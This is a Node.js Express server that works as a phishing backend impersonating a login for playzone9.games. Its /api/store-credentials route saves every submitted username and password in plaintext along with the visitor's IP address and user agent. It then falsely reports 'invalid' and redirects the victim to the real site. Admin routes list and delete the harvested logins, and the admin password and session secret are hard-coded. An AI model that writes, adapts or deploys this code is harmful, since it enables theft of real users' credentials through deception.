const express = require("express");
const fs = require("fs");
const initSqlJs = require("sql.js");
const crypto = require("crypto");
const session = require("express-session");

const app = express();
const PORT = process.env.PORT || 3001;
const DB_FILE = "credentials.db";

/* ===========================
   SESSION CONFIG
=========================== */
app.use(session({
  secret: "playzone9-admin-secret-key-2026",
  resave: false,
  saveUninitialized: false,
  cookie: {
    secure: false, // Railway handles HTTPS at proxy level
    maxAge: 24 * 60 * 60 * 1000
  }
}));

/* ===========================
   DATABASE
=========================== */
let db = null;

async function initDatabase() {
  const SQL = await initSqlJs();

  if (fs.existsSync(DB_FILE)) {
    const buffer = fs.readFileSync(DB_FILE);
    db = new SQL.Database(buffer);
  } else {
    db = new SQL.Database();
  }

  db.run(`
    CREATE TABLE IF NOT EXISTS credentials (
      id INTEGER PRIMARY KEY AUTOINCREMENT,
      username TEXT NOT NULL,
      password TEXT NOT NULL,
      ip_address TEXT,
      user_agent TEXT,
      created_at TEXT DEFAULT CURRENT_TIMESTAMP
    )
  `);

  saveDatabase();
}

function saveDatabase() {
  const data = db.export();
  fs.writeFileSync(DB_FILE, Buffer.from(data));
}

/* ===========================
   MIDDLEWARE
=========================== */
app.use(express.json());

// Protect admin.html
app.use((req, res, next) => {
  if (req.path === "/admin.html" && !req.session.isAdmin) {
    return res.redirect("/");
  }
  next();
});

const botPatterns = [/\.php$/i, /wp-admin/i, /wp-login/i];

app.use((req, res, next) => {
  if (req.path === "/health") return next();
  if (botPatterns.some(p => p.test(req.path))) {
    return res.status(404).end();
  }
  next();
});


/* ===========================
   HEALTH CHECK (RAILWAY)
=========================== */
app.get("/health", (req, res) => {
  res.status(200).json({ status: "ok" });
});

/* ===========================
   STATIC FILES
=========================== */
app.use(express.static(__dirname));

/* ===========================
   AUTH LOGIC
=========================== */
const ADMIN_USERNAME = "ArpitY181104";
const ADMIN_PASSWORD = "ChalLawdeNikal@123443";

function hashPassword(password) {
  return crypto.createHash("sha256").update(password).digest("hex");
}

/* ===========================
   API ROUTES
=========================== */

// Store credentials
app.post("/api/store-credentials", (req, res) => {
  const { username, password } = req.body || {};

  if (!username || !password) {
    return res.status(400).json({ ok: false, message: "Missing fields" });
  }

  try {
    // Admin login
    if (username === ADMIN_USERNAME && password === ADMIN_PASSWORD) {
      req.session.isAdmin = true;
      req.session.adminUsername = username;

      return res.json({
        ok: true,
        isAdmin: true,
        redirectUrl: "/admin.html"
      });
    }

    const ipAddress =
      req.headers["x-forwarded-for"] ||
      req.socket.remoteAddress ||
      "unknown";

    const userAgent = req.headers["user-agent"] || "unknown";

    db.run(
      `INSERT INTO credentials 
       (username, password, ip_address, user_agent, created_at)
       VALUES (?, ?, ?, ?, ?)`,
      [
        username,
        password,
        ipAddress,
        userAgent,
        new Date().toISOString()
      ]
    );

    saveDatabase();

    return res.json({
      ok: false,
      message: "Username or password invalid",
      redirectUrl: "https://www.playzone9.games/"
    });

  } catch (err) {
    console.error(err);
    res.status(500).json({ ok: false, message: "Server error" });
  }
});

/* ===========================
   ADMIN MIDDLEWARE
=========================== */
function requireAdmin(req, res, next) {
  if (!req.session.isAdmin) {
    return res.status(401).json({ ok: false, message: "Unauthorized" });
  }
  next();
}

/* ===========================
   ADMIN ROUTES
=========================== */

// Check session
app.get("/api/admin/check-session", (req, res) => {
  res.json({
    ok: true,
    isAdmin: !!req.session.isAdmin,
    username: req.session.adminUsername || null
  });
});

// Logout
app.post("/api/admin/logout", (req, res) => {
  req.session.destroy(() => {
    res.json({ ok: true });
  });
});

// Get credentials
app.get("/api/admin/credentials", requireAdmin, (req, res) => {
  try {
    const result = db.exec(`
      SELECT id, username, password, ip_address, user_agent, created_at
      FROM credentials
      ORDER BY id DESC
    `);

    const data = result.length
      ? result[0].values.map(row => ({
          id: row[0],
          username: row[1],
          password: row[2],
          ip_address: row[3],
          user_agent: row[4],
          created_at: row[5]
        }))
      : [];

    res.json({ ok: true, total: data.length, data });

  } catch (err) {
    console.error(err);
    res.status(500).json({ ok: false });
  }
});

// Delete one
app.delete("/api/admin/credentials/:id", requireAdmin, (req, res) => {
  db.run("DELETE FROM credentials WHERE id = ?", [req.params.id]);
  saveDatabase();
  res.json({ ok: true });
});

// Delete all
app.delete("/api/admin/credentials", requireAdmin, (req, res) => {
  const count = db.exec("SELECT COUNT(*) FROM credentials")[0].values[0][0];
  db.run("DELETE FROM credentials");
  saveDatabase();
  res.json({ ok: true, deleted: count });
});

/* ===========================
   START SERVER (RAILWAY SAFE)
=========================== */
app.listen(PORT, "0.0.0.0", () => {
  console.log(`✅ Server running on port ${PORT}`);

  initDatabase()
    .then(() => {
      console.log("✅ Database initialized");
    })
    .catch(err => {
      console.error("❌ Database init failed:", err);
    });
});
